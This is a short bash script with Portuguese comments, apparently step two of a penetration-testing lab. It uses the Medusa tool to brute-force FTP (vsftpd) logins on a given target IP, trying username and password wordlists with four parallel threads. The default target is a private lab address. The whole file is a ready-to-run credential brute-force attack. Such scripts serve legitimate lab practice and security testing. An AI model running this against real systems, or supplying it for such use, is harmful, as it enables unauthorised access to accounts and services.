#!/bin/bash
# Forca bruta em FTP (vsftpd) usando Medusa.
# Uso: ./02_ftp_bruteforce.sh <ip_do_alvo>

ALVO="${1:-192.168.56.102}"
DIR="$(dirname "$0")/.."

medusa -h "$ALVO" \
  -U "$DIR/wordlists/usuarios.txt" \
  -P "$DIR/wordlists/senhas.txt" \
  -M ftp \
  -t 4
